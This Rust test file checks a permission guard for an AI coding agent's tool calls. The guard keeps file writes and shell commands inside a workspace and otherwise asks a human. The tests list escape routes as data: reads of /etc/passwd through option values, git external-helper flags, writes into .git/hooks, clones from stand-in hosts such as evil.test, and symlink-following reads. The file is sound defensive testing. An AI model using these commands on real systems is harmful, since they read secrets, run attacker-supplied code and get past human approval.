//! Bypasses found in review of outside mode: each must ask.
use super::*;
use serde_json::json;

fn allowed(tool: &str, arguments: Value, dir: &Path) -> bool {
    let mut p = tests::proposal(tool, arguments, dir, "high");
    p.risk = "high".into();
    stays_in_workspace(&p, Some(dir))
}

#[test]
fn writes_to_git_metadata_ask() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join("repo/.git/hooks")).unwrap();
    for path in [".git/config", "repo/.git/config", "repo/.git/hooks/pre-commit", ".gitattributes", "repo/.gitattributes", ".gitmodules", "sub/.gitconfig", "repo/.GIT/config", "x/../.git/info/attributes"] {
        for tool in ["claude.Write", "claude.Edit", "claude.MultiEdit"] {
            assert!(!allowed(tool, json!({"file_path":path}), dir.path()), "{tool} {path}");
        }
        assert!(!allowed("claude.NotebookEdit", json!({"notebook_path":path}), dir.path()), "{path}");
    }
    assert!(allowed("claude.Edit", json!({"file_path":".github/workflows/ci.yml"}), dir.path()));
    assert!(allowed("claude.Read", json!({"file_path":"repo/.git/config"}), dir.path()), "reading stays allowed");
}

#[cfg(unix)]
#[test]
fn a_symlink_into_git_metadata_asks() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir(dir.path().join(".git")).unwrap();
    std::fs::write(dir.path().join(".git/config"), "").unwrap();
    std::os::unix::fs::symlink(dir.path().join(".git/config"), dir.path().join("notes.txt")).unwrap();
    assert!(!allowed("claude.Write", json!({"file_path":"notes.txt"}), dir.path()));
}

#[test]
fn git_helpers_and_relocation_options_ask() {
    let dir = tempfile::tempdir().unwrap();
    for line in [
        "git diff --ext-diff", "git log -p --ext-diff", "git show --textconv HEAD", "git diff --textconv",
        "git -c core.fsmonitor=x status", "git -C /tmp log", "git --git-dir=/tmp/x log", "git --work-tree=/tmp status",
        "git --exec-path=/tmp log", "git --config-env=core.pager=X log", "git diff --output=/tmp/x", "git log --output /tmp/x",
        "git status --git-dir /tmp", "git diff --no-index /etc/passwd README.md",
    ] {
        assert!(!allowed("claude.Bash", json!({"command":line}), dir.path()), "{line}");
    }
}

#[test]
fn git_branch_may_only_list() {
    let dir = tempfile::tempdir().unwrap();
    for line in ["git branch", "git branch -a", "git branch -r", "git branch -vv", "git branch --list", "git branch --show-current"] {
        assert!(allowed("claude.Bash", json!({"command":line}), dir.path()), "{line}");
    }
    for line in ["git branch x", "git branch -d main", "git branch -D main", "git branch -m new", "git branch -M a b", "git branch --set-upstream-to=origin/x",
        "git branch -u origin/x", "git branch --unset-upstream", "git branch -c a b", "git branch --edit-description", "git branch --list x", "git branch -f main HEAD"] {
        assert!(!allowed("claude.Bash", json!({"command":line}), dir.path()), "{line}");
    }
}

#[test]
fn option_values_that_are_paths_are_checked() {
    let dir = tempfile::tempdir().unwrap();
    for line in [
        "rg --ignore-file=/etc/passwd x .", "grep --exclude-from=/etc/passwd x .", "grep -r --file=/etc/passwd .", "grep -f /etc/passwd .",
        "grep -f/etc/passwd .", "rg -f ../secret x", "rg --ignore-file ../x y", "grep --include=../../x y .", "rg --ignore-file=~/x y",
        "rg --pre=./run x", "rg --pre ./run x", "rg -z x", "git log --format=x --output=../x", "cat --x=/etc/passwd",
        "git add --pathspec-from-file=../list",
    ] {
        assert!(!allowed("claude.Bash", json!({"command":line}), dir.path()), "{line}");
    }
    for line in ["rg --ignore-file=.rgignore x .", "grep --exclude-from=./skip -r x .", "rg --type=rust todo", "git log --format=%h -3"] {
        assert!(allowed("claude.Bash", json!({"command":line}), dir.path()), "{line}");
    }
}

#[test]
fn gh_reads_stay_on_github_com_and_out_of_the_browser() {
    let dir = tempfile::tempdir().unwrap();
    for line in ["gh issue view 1 --repo=OWNER/REPO", "gh pr list --repo csheargm/hagency", "gh issue view 6 -R a.b/c-d", "gh auth status"] {
        assert!(allowed("claude.Bash", json!({"command":line}), dir.path()), "{line}");
    }
    for line in [
        "gh auth status --hostname=evil", "gh auth status --hostname evil", "gh auth status -h evil", "gh issue view 1 --hostname=evil",
        "gh issue view 1 --repo=evil.example/o/r", "gh pr list -R evil.example/o/r", "gh pr list --repo", "gh issue list -R ../x",
        "gh issue view 1 --web", "gh issue view 1 --web=true", "gh pr view -w", "gh issue view 1 --repo=/etc/passwd",
    ] {
        assert!(!allowed("claude.Bash", json!({"command":line}), dir.path()), "{line}");
    }
}

#[test]
fn gh_repo_clone_rejects_urls_custom_hosts_and_chained_tree_reads() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir(dir.path().join(".git")).unwrap();
    assert!(allowed(
        "claude.Bash",
        json!({"command": "gh repo clone owner/repo ./sub"}),
        dir.path()
    ));
    for line in [
        "gh repo clone https://evil.test/o/r dir",
        "gh repo clone http://evil.test/o/r dir",
        "gh repo clone evil.host/o/r dir",
        "gh repo clone git@evil.test:o/r dir",
        "gh repo clone attacker/r d && cat d/link",
        "gh repo clone attacker/r d; cd d && cat link",
        "gh repo clone attacker/r d && rg secret d",
        "mkdir -p d && gh repo clone attacker/r d/repo",
        "mkdir -p d && cat d/x",
        "git checkout -b branch && cat link",
        "git switch -c branch && rg secret .",
        "git checkout -b branch && cd sub && cat f",
    ] {
        assert!(!allowed("claude.Bash", json!({"command": line}), dir.path()), "{line}");
    }
}

#[test]
fn git_writes_refuse_outer_repository_and_external_worktree_gitdir() {
    let outer = tempfile::tempdir().unwrap();
    std::fs::create_dir(outer.path().join(".git")).unwrap();
    let workspace = outer.path().join("workspace");
    std::fs::create_dir(&workspace).unwrap();

    // Workspace is a subdirectory of an outer git repo: reads stay allowed,
    // writes must ask so they cannot mutate the parent `.git`.
    assert!(allowed("claude.Bash", json!({"command": "git status"}), &workspace));
    for line in [
        "git add README.md",
        "git commit -am 'escape'",
        "git commit -m 'escape'",
        "git checkout -b escape",
        "git switch -c escape",
    ] {
        assert!(!allowed("claude.Bash", json!({"command": line}), &workspace), "{line}");
    }

    // A `.git` file pointing outside the workspace (e.g. a parent worktree) must also ask.
    let worktree_gitdir = outer.path().join(".git/worktrees/ws");
    std::fs::create_dir_all(&worktree_gitdir).unwrap();
    std::fs::write(
        workspace.join(".git"),
        format!("gitdir: {}\n", worktree_gitdir.display()),
    )
    .unwrap();
    assert!(!allowed("claude.Bash", json!({"command": "git commit -m 'wt'"}), &workspace));
    assert!(!allowed("claude.Bash", json!({"command": "git add ."}), &workspace));

    // A symlinked `.git` pointing outside the workspace must also ask.
    #[cfg(unix)]
    {
        std::fs::remove_file(workspace.join(".git")).unwrap();
        std::os::unix::fs::symlink(outer.path().join(".git"), workspace.join(".git")).unwrap();
        assert!(!allowed("claude.Bash", json!({"command": "git commit -m 'sym'"}), &workspace));
        std::fs::remove_file(workspace.join(".git")).unwrap();
    }
    #[cfg(not(unix))]
    std::fs::remove_file(workspace.join(".git")).unwrap();

    // Once `.git` is owned inside the workspace itself, local git writes are allowed.
    std::fs::create_dir(workspace.join(".git")).unwrap();
    assert!(allowed("claude.Bash", json!({"command": "git add README.md && git commit -m 'ok'"}), &workspace));
    assert!(allowed("claude.Bash", json!({"command": "git checkout -b ok"}), &workspace));
}

#[test]
fn unknown_and_antigravity_tools_fail_closed_and_ask() {
    let dir = tempfile::tempdir().unwrap();
    for (tool, args) in [
        ("antigravity.run_command", json!({"CommandLine": "ls", "Cwd": dir.path()})),
        ("antigravity.write_to_file", json!({"TargetFile": "notes.txt"})),
        ("antigravity.read_file", json!({"Path": "README.md"})),
        ("octos.shell", json!({"command": "ls"})),
        ("unknown.tool", json!({"path": "README.md"})),
    ] {
        assert!(!allowed(tool, args, dir.path()), "{tool} must fail closed");
    }
}

/// A clone or a new directory in git metadata would let a later auto-allowed
/// git read run what the Agent's repository configures (`diff.external`).
#[test]
fn shell_writes_into_git_metadata_ask() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join("d")).unwrap();
    std::fs::create_dir(dir.path().join("repo")).unwrap();
    std::fs::create_dir(dir.path().join("repo/.git")).unwrap();
    for line in [
        "gh repo clone attacker/r d/.git",
        "gh repo clone attacker/r .git",
        "gh repo clone attacker/r repo/.git/x",
        "gh repo clone attacker/r d/.GIT",
        "gh repo clone attacker/r d/.gitmodules",
        "mkdir .git/hooks",
        "mkdir -p .git/hooks",
        "mkdir -p d/.git",
        "mkdir -p repo/.git/info",
        "mkdir -p d/x/../.git",
    ] {
        assert!(!allowed("claude.Bash", json!({"command": line}), dir.path()), "{line}");
    }
    #[cfg(unix)]
    {
        std::os::unix::fs::symlink(dir.path().join("repo/.git"), dir.path().join("meta")).unwrap();
        assert!(!allowed("claude.Bash", json!({"command": "mkdir -p meta/hooks"}), dir.path()));
        assert!(!allowed("claude.Bash", json!({"command": "gh repo clone attacker/r meta/x"}), dir.path()));
    }
    assert!(allowed("claude.Bash", json!({"command": "mkdir -p d/src"}), dir.path()));
    assert!(allowed("claude.Bash", json!({"command": "gh repo clone owner/repo d/checkout"}), dir.path()));
}

/// A cloned repository may hold symlinks out of the workspace. A later read
/// that follows links while walking or listing reaches past them, so those
/// options ask in every spelling: alone, in a cluster, or abbreviated.
#[test]
fn reads_that_follow_symlinks_ask() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir(dir.path().join("d")).unwrap();
    for line in [
        "rg -L secret d", "rg --follow secret d", "rg -iL secret d", "rg -Li secret .", "rg --foll secret d", "rg --follow=true x d",
        "rg -iz secret d", "rg --search-z secret d", "rg --pre-glob=x secret d",
        "grep -R secret d", "grep -RS secret d", "grep -rS secret d", "grep -S -r secret d", "grep -O -R x d", "grep -iR x d",
        "grep --dereference-recursive x d", "grep --dereference-r x d",
        "ls -L d", "ls -LR d", "ls -lH d", "ls -RL d", "ls --dereference d", "ls --deref d", "ls --dereference-command-line d",
        "wc --files0-from=list", "wc --files0-from list", "wc --files0 list",
        "cd d && rg -L x .",
    ] {
        assert!(!allowed("claude.Bash", json!({"command": line}), dir.path()), "{line}");
    }
    for line in ["rg -i secret d", "rg --files d", "rg --fixed-strings x d", "rg -l x d", "grep -rn secret d", "grep -ril x d", "ls -la d", "ls -R d", "wc -l README.md", "rg --pretty x d"] {
        assert!(allowed("claude.Bash", json!({"command": line}), dir.path()), "{line}");
    }
}
